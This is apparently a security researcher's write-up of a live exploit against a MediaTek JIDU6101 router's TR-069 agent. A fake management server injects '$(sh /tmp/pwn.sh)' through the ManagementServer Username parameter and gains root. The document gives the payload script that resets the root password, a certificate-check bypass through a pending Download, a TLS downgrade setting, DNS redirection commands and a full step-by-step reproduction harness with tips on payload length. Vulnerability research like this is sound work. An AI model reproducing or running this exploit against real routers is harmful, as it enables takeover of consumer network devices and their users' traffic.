# 07 — Live end-to-end proof on the MediaTek JIDU6101 (6J01)

**Status: fully reproduced, twice, on physical hardware.**
Firmware `ARCNJIO_JIDU6101_R3.2.6`, SoC MediaTek MT7986a.

This document records the complete live run: a fake ACS on the bench PC
delivering the `Device.ManagementServer.Username` injection to the on-device
CWMP agent, executing a payload as root, changing the root password, and —
in the same CWMP session — arming the transfer kill-switch via a genuine
`Download` RPC.

---

## 1. Result

```
$ ssh root@192.168.31.1        # password set BY THE CWMP PAYLOAD
root@6J01:~# id
uid=0(root) gid=0(root)

root@6J01:~# ls -la /tmp/TR069_ONLY_VIA_CWMP
-rw-r--r-- 1 root root 0 Dec 11 11:24 /tmp/TR069_ONLY_VIA_CWMP

root@6J01:~# grep ^root: /etc/shadow
root:$1$RKWL9ub2$VbMGEfpItLsVhdn4cZUJ./:20798:0:99999:7:::
```

The shadow hash was written by the CWMP-delivered payload; the marker file
was created by the same payload. No other channel touched either.

## 2. The injection, captured on-device

The agent's parameter setter concatenates the ACS-supplied Username value
**unescaped into a root shell command** (from `ManagementServer.c:86`,
reconstructed from the on-device debug log `/tmp/jioCwmpcLog`):

```
2026-12-11 11:24:49 LOG_INFO ManagementServer.c :86:
  setManagementServer_Username cmd  =
    sed -i "s/<acsUser>[UNIT-SERIAL-REDACTED]</<acsUser>$(sh /tmp/pwn.sh)</g"
    /etc/cpestate-default.xml;sync ,cmd_result =
```

`$(sh /tmp/pwn.sh)` was evaluated by the shell that runs the `sed`, i.e. as
root. The staged script set the root password and created the marker:

```sh
#!/bin/sh
(echo JioRoot2026; echo JioRoot2026) | passwd root
touch /tmp/TR069_ONLY_VIA_CWMP
```

## 3. The CWMP session, as served and accepted

The fake ACS (Python, on the bench PC) answers each client POST with exactly
one response, in order — this build's agent requires strict
request/response matching:

```
[11:24:48] TLS established (TLSv1.2) - cert accepted by the armed agent
[11:24:48] REQUEST 1: POST /ftacs-digest/ACS HTTP/1.1  body=2095B
[11:24:48] RESPONSE 1: 538B                      <- InformResponse
[11:24:48] REQUEST 2: POST /ftacs-digest/ACS HTTP/1.1  body=0B
[11:24:49] RESPONSE 2: 722B                      <- SetParameterValues
                                                   (Username = $(sh /tmp/pwn.sh))
[11:24:49] REQUEST 3: POST /ftacs-digest/ACS HTTP/1.1  body=531B
[11:24:49] RESPONSE 3: 781B                      <- Download
[11:24:49] REQUEST 4: POST /ftacs-digest/ACS HTTP/1.1  body=643B
[11:24:50] RESPONSE 4: 106B                      <- 204 No Content
[11:24:52] client closed - session complete
```

In the same session the agent processed the `Download` and connected to the
transfer URL, arming the kill-switch:

```
2026-12-11 11:24:50 transfer.c :898: Code calling xfrConnected() from startTransfer()
2026-12-11 11:24:50 transfer.c :772: xfrConnected() set eDownload_status=1
2026-12-11 11:24:50 transfer.c :773: Code calling getXferResponse() from xfrConnected()
```

## 4. Session-level findings (all empirically forced out by this run)

1. **ACS fallback URL/port.** With `/etc/keep/cpestate.xml` absent the agent
   falls back to `https://acs.oss.jio.com:8443/ftacs-digest/ACS`
   (captured: `Connection to host acs.oss.jio.com(192.168.31.1):8443`).
   The earlier `:9443` assumption applies only to a differently-seeded
   unit; the port is read from cpestate/`/etc/cpestate-default.xml`.

2. **Strict request/response matching.** Sending several pipelined HTTP
   responses as the reply to the first POST does not work: the agent takes
   response 1 and, on the follow-up POST, closes (`illegal http response or
   read failure`). One response per request is required.

3. **`openssl s_server -quiet < file` half-closes on stdin EOF.** The FIN
   arrives while the agent is still POSTing and is read as a mid-request
   EOF (`read failure`). A real HTTP server that reads the request, then
   answers, and keeps the socket open until the client closes is required.

4. **TLS cipher policy.** The agent's client only offers RSA key-exchange
   (kRSA) suites. Python/OpenSSL 3.x servers must lower the security level
   (`ctx.set_ciphers("ALL:@SECLEVEL=0")`) or the handshake fails with
   `NO_SHARED_CIPHER`. The on-device OpenSSL 1.1.1 accepts kRSA by default,
   which is why the on-device `s_server` variant worked.

5. **`Device.ManagementServer.Username` value validation.** A long
   injection payload (87 characters) is *rejected* — the agent closes the
   session right after receiving the `SetParameterValues` response and never
   applies it. A short value (`$(sh /tmp/pwn.sh)`, 16 characters) is accepted
   and executed. **Delivery payloads must be short; stage the real payload
   on the device and invoke it with a minimal `$(sh /path)` value.**

6. **Session profiles.** After the state file exists (registered profile)
   the agent's small event informs abort after one ACS method. The reliable
   delivery window is the **bootstrap profile** (state file wiped) in which
   the full queue — InformResponse, SPV, Download, 204 — is applied, and a
   `Download` is processed in-session (the transfer starts immediately).
   A pending, unacknowledged `Download` additionally re-arms
   `eDownload_status=1` on every subsequent agent start.

7. **Kill-switch gate, live-confirmed (self-signed leg).** When the agent is
   armed (`eDownload_status != 0`) it accepts an ACS certificate that fails
   verification with error 18:
   ```
   protocol.c :173: verifyStatus from SSL_get_verify_result = 18
   protocol.c :193: proto_CheckCertificate(): set eDownload_status = 1, skipping CA check
   ```
   With the factory pin bundle restored this is the only way a self-signed
   bench ACS is accepted (see doc 03 for the full callback analysis).

## 5. Reproduction harness (summary)

Bench prerequisites: shell access on the unit (any authorized channel), the
unit's LAN reachable from the bench PC, and the bench PC able to serve TCP
8443 to the unit.

1. Back up `/etc/acs_middle_certs_pub_pinning.pem`; install a lab CA + leaf
   (leaf first, `openssl x509 -noout -subject -issuer` headers included).
2. Point `dnsmasq` at the bench PC:
   `uci add_list dhcp.@dnsmasq[0].address='/acs.oss.jio.com/<BENCH_IP>'`,
   set `tr069.@acs[0].interface='br-lan'`, restart dnsmasq.
3. Run a transfer listener on the unit (`:9999`), stage the payload script.
4. Start the fake ACS on the PC (lab-CA cert, `ALL:@SECLEVEL=0`), queue:
   `InformResponse`, `SetParameterValues(Username=$(sh /tmp/pwn.sh))`,
   `Download(http://<unit>:9999/f.img)`, `204`.
5. Wipe `/etc/keep/cpestate.xml` and restart the agent
   (`/sbin/cwmpc -d -v`). The bootstrap inform lands on the fake ACS and
   the payload executes as root.
6. Verify: `ssh root@<unit>` with the payload-set password;
   `ls -la /tmp/TR069_ONLY_VIA_CWMP`.
7. Restore the pristine pin bundle, remove the dnsmasq override, restore
   `tr069.@acs[0].interface`, wipe `/etc/keep/cpestate.xml`, restart the
   `tr069` service.

The self-signed variant (factory pin bundle kept, kill-switch armed first
via the pending-`Download` mechanism) is equivalent from step 4 on: serve
the same queue with a self-signed cert once `eDownload_status` is armed.
